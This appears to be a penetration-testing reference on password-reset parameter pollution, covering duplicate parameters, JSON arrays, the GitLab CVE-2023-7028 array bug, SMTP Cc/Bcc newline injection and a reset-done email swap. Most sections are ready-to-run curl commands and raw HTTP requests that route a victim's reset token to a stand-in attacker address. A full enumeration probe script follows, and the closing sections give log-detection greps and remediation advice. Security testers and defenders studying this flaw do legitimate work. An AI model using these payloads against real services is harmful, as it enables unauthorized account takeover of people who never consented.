# Password Reset Email Parameter Pollution

## Overview

Password reset flows vulnerable to family of parameter pollution attacks causing reset token — generated for victim — to be delivered to attacker-controlled address. Root cause: mismatch between how server selects account to reset and how it decides where to send reset email. When these two decisions are made by different code paths, different services, or with different input handling, attacker can drive them apart.

Vulnerability class:

- **URL-encoded duplicate parameters** — `email=victim&email=attacker` in form-encoded body
- **JSON array email injection** — replacing `"email":"victim"` with `"email":["victim","attacker"]`
- **Rails array notation** — `user[email][]=victim&user[email][]=attacker` (exploited in CVE-2023-7028)
- **SMTP CC/BCC newline injection** — injecting `%0ACc:attacker@...` or `%0ABcc:attacker@...`
- **Newline email bypass on registration** — appending `%0a` to bypass duplicate-account checks
- **Reset-done email parameter swap** — supplying different email in password-set POST body
- **Microservice JSP/PHP parsing differential** — different parameter precedence rules across stacks

All variants lead to full ATO without victim interaction (assuming no 2FA).

---

## Indicators of Vulnerability

- Password reset POST body includes explicit `email` parameter
- Reset-done endpoint also accepts `email` parameter in body
- JSON content type accepted on reset initiation endpoint
- Mixed technology stacks across API paths
- Reset URL contains token as query parameter (Referer leakage risk)

```bash
# Technology detection
curl -I https://target.example.com/forgot-password
# Look for: X-Powered-By, Server, Set-Cookie naming

# Check for Rails array parameter support
curl -X POST https://target.example.com/users/password/new \
  -d "user[email][]=test@example.com"
# If 200/redirect rather than 400 → array params accepted

# GitLab version check (CVE-2023-7028: 16.1.0–16.7.1)
curl -sk "https://target.example.com/api/v4/version"
```

---

## Variants

### Variant 1: URL-Encoded Duplicate Parameters (Form Body HPP)

**Parameter resolution by technology:**

| Technology | Behaviour with duplicates |
|---|---|
| PHP | Last value wins |
| JSP (Java Servlet) | First value wins |
| ASP.NET | All values concatenated with comma |
| Ruby on Rails | Last value wins (or array if `[]` notation) |
| Python (Django/Flask) | Last value wins |
| Node.js (Express) | Last value wins (or array via `qs`) |

```http
POST /forgot HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@example.com&email=attacker@attacker.example.com
```

```bash
curl -X POST "https://target.example.com/forgot" \
  -d "email=victim@example.com&email=attacker@attacker.example.com"

# Array notation
curl -X POST "https://target.example.com/forgot" \
  -d "email[]=victim@example.com&email[]=attacker@attacker.example.com"

# Comma-separated
curl -X POST "https://target.example.com/forgot" \
  -d "email=victim@example.com,attacker@attacker.example.com"
```

**Outcome:** Token generated for `victim@example.com`; reset email delivered to both.

---

### Variant 2: JSON Array Email Injection

```http
POST /api/forgot-password HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email":["victim@example.com","attacker@attacker.example.com"],"token":"some-random-token"}
```

```bash
# Single-element array (tests whether arrays accepted at all)
curl -X POST https://target.example.com/api/forgot-password \
  -H 'Content-Type: application/json' \
  -d '{"email":["victim@example.com"]}'
```

---

### Variant 3: Rails Array Notation — CVE-2023-7028 (GitLab)

GitLab CE/EE 16.1.0–16.7.1 accepted `user[email]` as array. GitLab looked up account using first email, sent reset token to **all** addresses in array. CVSS 10.0 — unauthenticated, no user interaction required.

| Branch | Unpatched | Patched |
|---|---|---|
| 16.1.x | 16.1.0 – 16.1.5 | 16.1.6 |
| 16.2.x | 16.2.0 – 16.2.8 | 16.2.9 |
| 16.3.x | 16.3.0 – 16.3.6 | 16.3.7 |
| 16.4.x | 16.4.0 – 16.4.4 | 16.4.5 |
| 16.5.x | 16.5.0 – 16.5.5 | 16.5.6 |
| 16.6.x | 16.6.0 – 16.6.3 | 16.6.4 |
| 16.7.x | 16.7.0 – 16.7.1 | 16.7.2 |

```http
POST /users/password HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

authenticity_token=CSRF_TOKEN&user%5Bemail%5D%5B%5D=victim%40example.com&user%5Bemail%5D%5B%5D=attacker%40attacker.example.com
```

```bash
# Non-destructive PoC — use two attacker-controlled emails
curl -sk -X POST "https://target.example.com/users/password" \
  -d "user%5Bemail%5D%5B%5D=attacker-email1%40example.com&user%5Bemail%5D%5B%5D=attacker-email2%40example.com"
```

```bash
# Detection in GitLab logs
grep "/users/password" /var/log/gitlab/gitlab-rails/production_json.log \
  | grep -E '\[.*@.*,.*@.*\]'
grep "PasswordsController#create" /var/log/gitlab/gitlab-rails/audit_json.log \
  | grep -E '\[.*@.*,.*@.*\]'
```

**Note:** Accounts w/ 2FA enabled partially protected — password reset succeeds but login blocked by second factor.

---

### Variant 4: SMTP CC/BCC Newline Injection

```php
<?php
// Vulnerable — email parameter used directly in mail()
$to = $_POST['email'];
mail($to, $subject, $message, $headers);
// If $to = "victim@example.com\nCc:attacker@attacker.example.com"
// mail() sends to both addresses
?>
```

```bash
# Newline CC injection
curl -X POST "https://target.example.com/forgot" \
  -d "email=victim@example.com%0ACc:attacker@attacker.example.com"

# BCC injection
curl -X POST "https://target.example.com/forgot" \
  -d "email=victim@example.com%0ABcc:attacker@attacker.example.com"

# CRLF variant
curl -X POST "https://target.example.com/forgot" \
  -d "email=victim@example.com%0D%0ACc:attacker@attacker.example.com"
```

---

### Variant 5: Microservice JSP/PHP Parsing Differential

```
JSP service  → sees email = victim@example.com  → generates token for victim's account
PHP service  → sees email = attacker@attacker.example.com → sends reset email to attacker
```

```bash
# Duplicate JSON keys (behavior is parser-dependent)
curl -X POST "https://target.example.com/dream-auth/forgot" \
  -H 'Content-Type: application/json' \
  -d '{"email":"victim@example.com","email":"attacker@attacker.example.com"}'

# Combined HPP + SMTP CC injection
curl -X POST "https://target.example.com/dream-auth/forgot" \
  -d "email=victim@example.com%0ACc:attacker@attacker.example.com&email=attacker@attacker.example.com"
```

**Parameter resolution quick reference:**

| Technology | First duplicate | Last duplicate | Both |
|---|---|---|---|
| JSP | ✓ first | | |
| PHP | | ✓ last | |
| ASP.NET | | | ✓ concatenated |
| Rails | | ✓ last | ✓ array w/ `[]` |
| Express/Node | | ✓ last | ✓ array via qs |
| Django/Flask | | ✓ last | |

---

### Variant 6: Newline Email Bypass on Registration

```http
# Normal registration (blocked):
POST /user/register HTTP/1.1
email=victim@example.com
Response: {"registerStatus":false,"error":"Email already in use"}

# Newline bypass (succeeds):
email=victim@example.com%0a
Response: {"registerStatus":true,"redirect_to":"/"}
```

Session cookie maps to victim's account. Duplicate-check query uses `=` comparison that does not strip trailing newline; account creation strips whitespace before lookup, matching `victim@example.com`.

```bash
# Additional bypass characters to test (append to existing email address):
# %0a  → LF
# %0d  → CR
# %0d%0a → CRLF
# %20  → space
# %09  → tab
# %00  → null byte
# .    → trailing dot
```

---

### Variant 7: Reset-Done Email Parameter Swap

**Step 1 — Obtain valid reset token for attacker's own account:**

```http
POST /user/forgot-password HTTP/1.1
email=attacker@attacker.example.com
```

**Step 2 — Click reset link, intercept password-set request:**

```http
POST /user/password-reset-done HTTP/1.1
email=attacker@attacker.example.com&password=NewPass123&confirm_password=NewPass123
```

**Step 3 — Swap email parameter:**

```http
POST /user/password-reset-done HTTP/1.1
email=victim@example.com&password=NewPass123&confirm_password=NewPass123

Response: {"status":"success"}  — victim's password is now NewPass123
```

```bash
# If reset URL contains Base64-encoded value, decode it to reveal bound account:
echo "Mzk3Njk1LGF0dGFja2VyQGdtYWlsLmNvbQ==" | base64 -d
# Decodes to: 397695,attacker@gmail.com
# Server should use this bound value, not POST body email
```

---

## Validation and Impact Demonstration

### Full Enumeration Probe Sequence

```bash
TARGET="https://target.example.com"
VICTIM="victim@example.com"
ATTACKER="attacker@attacker.example.com"

# 1. URL-encoded duplicate parameters
curl -X POST "$TARGET/forgot" -d "email=$VICTIM&email=$ATTACKER"

# 2. Array bracket notation
curl -X POST "$TARGET/forgot" -d "email[]=$VICTIM&email[]=$ATTACKER"

# 3. Comma-separated single value
curl -X POST "$TARGET/forgot" -d "email=$VICTIM,$ATTACKER"

# 4. JSON array
curl -X POST "$TARGET/forgot" -H 'Content-Type: application/json' \
  -d "{\"email\":[\"$VICTIM\",\"$ATTACKER\"]}"

# 5. JSON duplicate keys
curl -X POST "$TARGET/forgot" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$VICTIM\",\"email\":\"$ATTACKER\"}"

# 6. SMTP newline CC injection
curl -X POST "$TARGET/forgot" --data-urlencode "email=$VICTIM
Cc:$ATTACKER"

# 7. BCC injection
curl -X POST "$TARGET/forgot" --data-urlencode "email=$VICTIM
Bcc:$ATTACKER"

# 8. Rails array notation
curl -X POST "$TARGET/users/password" \
  -d "authenticity_token=CSRF&user[email][]=$VICTIM&user[email][]=$ATTACKER"
```

### Confirming Attack

1. Set up two attacker-controlled email addresses
2. Use one as "victim" and other as "attacker" in payloads
3. Confirm whether both inboxes receive same reset link

### Impact Summary

| Scenario | Impact |
|---|---|
| No 2FA on target account | Full account takeover |
| 2FA enabled (GitLab, similar) | Password reset succeeds; login blocked by second factor |
| Account used for SSO/OAuth | Downstream application access |
| Admin account | Full application compromise |

---

## Key Takeaways

- **Parameter pollution in password reset = consistently high-severity.** Token cryptographically sound but dispatch mechanism exploitable.
- **Vulnerability invisible in normal testing.** Requires observing whether second email receives copy.
- **Microservice architectures amplify risk.** Different parsing rules across service boundaries.
- **SMTP injection requires only unsanitized email field** — no special privileges.
- **Reset-done email swap** = design flaw: server should never accept email/user identifier from client on password-set step. Token alone must determine which account.
- **Always test all code paths:** main reset flow may be hardened while reset-done, email-change confirmation, or recovery flows remain vulnerable.
- **Remediation:**
  - Enforce exactly one email value — reject arrays, duplicates, values containing newline characters
  - Bind reset action exclusively to token's associated account server-side; never trust client-supplied email on reset-done endpoint
  - Use configured `BASE_URL` constant for reset link generation; never read `Host` header to construct URLs
  - Sanitize email values before SMTP function — strip `\r`, `\n`, disallow comma-delimited multiple addresses
  - Mark tokens as used immediately on first use; enforce short TTL (15–60 minutes)
  - Apply `Referrer-Policy: no-referrer` on reset pages; avoid tokens in URL query parameters
